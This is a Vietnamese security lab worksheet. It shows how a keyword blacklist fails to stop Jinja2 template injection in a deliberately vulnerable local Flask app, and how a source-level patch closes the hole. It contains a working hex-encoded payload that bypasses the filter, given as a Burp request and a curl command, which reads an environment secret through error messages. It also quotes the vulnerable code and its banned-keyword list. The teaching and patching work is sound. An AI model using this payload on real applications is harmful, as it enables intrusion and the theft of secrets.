# CP2 — Bypass filter, Vá & Chứng minh vá (Burp: /safe-render → defense)

## Sinh viên học được gì

- Dùng **Burp Repeater** để né một **blacklist từ khóa** trên ô "Xem trước bình luận": hex-encode tên thuộc tính + đẩy chuỗi cấm sang tham số URL khác vẫn đọc được env.
- Cách **vá tại nguồn** (không render input như template, không `str(e)`) khác "vá bằng blacklist", và cách **tự chứng minh** bằng cách **gửi lại đúng request Repeater** sang bản vá và thấy nó **không còn rò**.
- Vì sao **differential** (cùng request: victim rò / defense im) thuyết phục hơn "đọc code thấy đã sửa".

Kết thúc CP2 bạn phải trả lời được: *"blacklist thất bại ở đâu, và mỗi thay đổi trong bản vá đóng đúng mắt xích nào?"*

---

## 1. Xác nhận lỗ hổng — bề mặt thứ hai và điều kiện bypass

Bề mặt CP2 là ô **"Xem trước bình luận"** (trang chi tiết truyện) → trong Burp history hiện `GET /safe-render?content=…`. Endpoint này *có* lọc, nhưng lọc sai cách.

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| Blacklist chuỗi thô | `victim/app.py` `/safe-render`: chặn `_`, `os`, `system`, `popen`, `globals`… trong `content` | Chỉ quét `content` dạng thô → né bằng hex/encode |
| Vẫn `render_template_string` + `str(e)` | cùng route | Qua filter là SSTI + kênh lỗi như CP1 |
| Tham số phụ không bị lọc | payload đọc `request.args.key` | Đưa tên biến cấm (`FLAG_TASK4`) qua **param khác** → `content` không chứa từ cấm |

Vì sao bypass khớp: `__globals__`, `os` viết hex (`\x5f\x5f…`) nên không khớp blacklist; `FLAG_TASK4` (chứa `_`) đẩy qua `&key=` → `content` sạch, filter cho qua, rồi `request.args.key` đọc lại tên env ở server.

---

## 2. Bypass trong Burp Repeater

1. Ở trang chi tiết truyện, bấm **"Xem trước"** một bình luận bất kỳ → bắt `GET /safe-render?content=…` trong Proxy history → **Send to Repeater**.
2. Thử `content={{ os }}` → **403** `Blocked: Suspicious content detected!` (blacklist bắt được). Nhiệm vụ: né nó.
3. Thay `content` bằng payload hex-bypass **và thêm param `key`** (Repeater cho sửa cả query string):
   ```http
   GET /safe-render?content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}&key=FLAG_TASK4 HTTP/1.1
   ```
   (URL-encode phần `content` bằng Ctrl+U; giữ `&key=FLAG_TASK4` ngoài phần encode.)
4. **Send** → **500**, body rò `FLAG{BYPASS_F1lt3r…}`.

> **Fallback `curl`:**
> ```bash
> curl -sG "http://localhost:5000/safe-render" \
>   --data-urlencode 'content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}' \
>   --data-urlencode 'key=FLAG_TASK4'
> ```

Kiểm chứng tự động: `./script.sh run` → `evidence/insecure/summary.json` `bypassLeak:true`.

---

## 3. Vá & chứng minh vá — so sánh mã trước/sau và vì sao

Bản vá `defense/app.py` **giữ nguyên UI (cùng site MangaVerse)**, chỉ đổi cách xử lý input. Ba thay đổi cốt lõi:

### Fix 1 — Không render input như template (đóng gốc SSTI)

```python
# victim/app.py — LỖ HỔNG
result = render_template_string(content)          # content bị BIÊN DỊCH + THỰC THI như Jinja2
return f'<pre>Update dữ liệu thành công</pre>'
```
```python
# defense/app.py — ĐÃ VÁ
return render_template('render.html', content=content)   # content là DỮ LIỆU chèn vào template tĩnh
```
**Vì sao:** `render_template_string(content)` coi chính chuỗi người dùng *là* template → mọi `{{…}}` được đánh giá (SSTI). `render_template('render.html', …)` nạp template **tĩnh từ file**; `content` chỉ là biến được chèn và **auto-escape** → không mã nào của attacker chạy. Đây là fix **gốc rễ**, đóng cả CP1 (`/render`) lẫn CP2 (`/safe-render`).

### Fix 2 — Không echo exception ra response (đóng kênh lỗi)

```python
# victim/app.py — LỖ HỔNG
except Exception as e:
    return f'<pre>Error: {str(e)}</pre>', 500     # str(e) ĐẨY dữ liệu ra client
```
```python
# defense/app.py — ĐÃ VÁ
except Exception as e:
    logger.error('render_page error | ip=%s | content=%r | err=%s',
                 request.remote_addr, content, str(e))   # chi tiết vào LOG nội bộ
    return '<pre>500 Internal Server Error</pre>', 500    # client chỉ thấy lỗi CHUNG CHUNG
```
**Vì sao:** oracle `[].index(<data>)` chỉ rò được vì `str(e)` in nguyên `ValueError: '<data> is not in list'` vào body. Đẩy chi tiết vào **log** + trả **500 generic** ⇒ dù còn exception cũng **không lộ dữ liệu**. (Ngay cả khi Fix 1 bị bỏ sót, Fix 2 vẫn bịt kênh khai thác "successful errors".)

### Fix 3 — Whitelist thay blacklist + tắt debug

```python
# victim/app.py — LỖ HỔNG
blacklist = ['_', 'os', 'system', 'popen', 'eval', 'exec',
             'import', 'class', 'subclasses', 'globals']
if any(b in content.lower() for b in blacklist):         # danh sách ĐEN → luôn bị né
    return '<h3>Blocked: Suspicious content detected!</h3>', 403
...
app.run(host='0.0.0.0', port=5000, debug=True)           # lộ traceback
```
```python
# defense/app.py — ĐÃ VÁ
return render_template('safe_render.html', content=content)   # escape as data, KHÔNG blacklist
...
app.run(host='0.0.0.0', port=5001, debug=False)               # không lộ traceback
```
**Vì sao:** blacklist là danh sách đen — luôn có cách lọt (chính CP2 đã né bằng hex `\x5f\x5f…` + đẩy `FLAG_TASK4` qua `request.args.key`). Cách đúng là **không nhận template từ user** (escape as data = "whitelist rỗng"), nên chẳng cần blacklist. `debug=False` chặn traceback Werkzeug phòng khi có lỗi khác.

### Tổng kết: mỗi lớp đóng mắt xích nào

| Lớp vá | Đóng mắt xích nào của chuỗi khai thác |
| --- | --- |
| Fix 1 · `render_template` | `content` thành dữ liệu → **triệt tiêu SSTI** (CP1 + CP2) |
| Fix 2 · generic error + log | Đóng **kênh lỗi** → oracle `ValueError` không nhét được gì ra |
| Fix 3 · whitelist + `debug=False` | Bỏ blacklist luôn-bị-né; không lộ traceback |

Vì sao **fix nguồn (1+2) là chính**: bỏ hẳn blacklist (Fix 3) đi mà vẫn an toàn — chỉ cần không-render-template + generic-error là chuỗi khai thác đã chết. Ba lớp = phòng thủ theo tầng.

### Chứng minh vá (differential) — tuần tự

Victim (`:5000`) và defense (`:5001`) **không chạy đồng thời** (dùng chung compose project;
`up-secure` sẽ hạ `:5000`). Vì vậy làm nối tiếp:

```bash
# 1) Trên victim: Send request CP1/CP2 trong Repeater → 500 RÒ flag (đã làm ở trên).
./script.sh up-secure     # 2) dựng bản vá → http://localhost:5001/ (:5000 lúc này tắt)
```
- Trong Repeater, đổi target/Host của **đúng request đó** sang `localhost:5001` → **Send**:
  - `:5001` (defense) → **200 escaped** (hoặc 500 generic), **không có flag** → bản vá chặn.
- Muốn xem cả hai cạnh nhau: dùng cổng M3 tự động (dựng tuần tự, khỏi cần Burp):
  ```bash
  ./script.sh run-secure   # evidence/secure/summary.json: mọi verdict false
  ./script.sh regress      # dựng cả hai, assert victim rò + defense chặn → pass:true
  ./script.sh check        # node --test (12 test): detector + assert tĩnh
  ```

---

## Bài nộp và kết luận

Nộp: (1) ảnh Burp Repeater — cùng một request cho **403 → 500 rò `FLAG{BYPASS…}`** (bypass), (2) ảnh cùng request gửi `:5000` (rò) vs `:5001` (không rò), (3) output `./script.sh regress` `pass:true`. Câu kết **giải thích tại sao**: blacklist chỉ quét `content` thô nên hex-encode + đẩy tên biến qua `key` là đủ né; bản vá đóng lỗ tại nguồn (render dữ liệu thay vì template, lỗi generic) nên cùng payload trở nên vô hại.

## Câu hỏi thảo luận
- Vì sao blacklist luôn thua whitelist/không-nhận-template? Liệt kê ≥3 hướng bypass còn lại.
- Generic error + log nội bộ đánh đổi gì về khả năng debug?
- Regression gate ngăn hồi quy kiểu nào nếu ai đó vô tình thêm lại `str(e)` hoặc `render_template_string`?
